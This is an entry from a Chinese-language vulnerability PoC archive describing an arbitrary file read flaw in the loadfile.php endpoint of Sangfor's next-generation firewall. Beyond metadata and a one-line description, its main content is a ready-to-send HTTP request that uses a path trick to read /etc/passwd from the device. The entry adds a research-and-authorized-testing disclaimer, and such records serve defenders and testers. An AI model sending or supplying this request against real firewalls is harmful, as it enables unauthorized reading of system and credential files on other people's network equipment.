---
title: 深信服下一代防火墙 /svpn_html/loadfile.php 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 深信服
product: 下一代防火墙
published: '2023-10-06'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/eed956ae-68f9-4e24-a79f-94bad31f46f4
biupoc_url: https://poc.biu.life/ti/1gARPh7eSA0xSaartvcHkw4ZVsZDFtO5qqXG1Lq9cjoIhKps1M4oiCAbHo_cDKPU2Rrshnr8jsRfRYBqETt0ERhX3YyP0dlJCJNBEezfhh0_3M2gVvcxVZbACckDuQf_KfbR1kqNyg
references:
- https://stack.chaitin.com/vuldb/detail/eed956ae-68f9-4e24-a79f-94bad31f46f4
---

# 深信服下一代防火墙 /svpn_html/loadfile.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1gARPh7eSA0xSaartvcHkw4ZVsZDFtO5qqXG1Lq9cjoIhKps1M4oiCAbHo_cDKPU2Rrshnr8jsRfRYBqETt0ERhX3YyP0dlJCJNBEezfhh0_3M2gVvcxVZbACckDuQf_KfbR1kqNyg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：下一代防火墙
- **收录日期**：2023-10-06
- **PoC 状态**：Public

## 描述

深信服下一代防火墙某历史版本存在任意文件读取漏洞

## PoC

```http
GET /svpn_html/loadfile.php?file=/etc/./passwd HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/37.0.2049.0 Safari/537.36
Y-Forwarded-For: [REDACTED]
```

独立文件：[`pocs/2023/2023_深信服下一代防火墙-svpn-html-loadfile-php-任意文件读取漏洞.http`](../../pocs/2023/2023_深信服下一代防火墙-svpn-html-loadfile-php-任意文件读取漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/eed956ae-68f9-4e24-a79f-94bad31f46f4
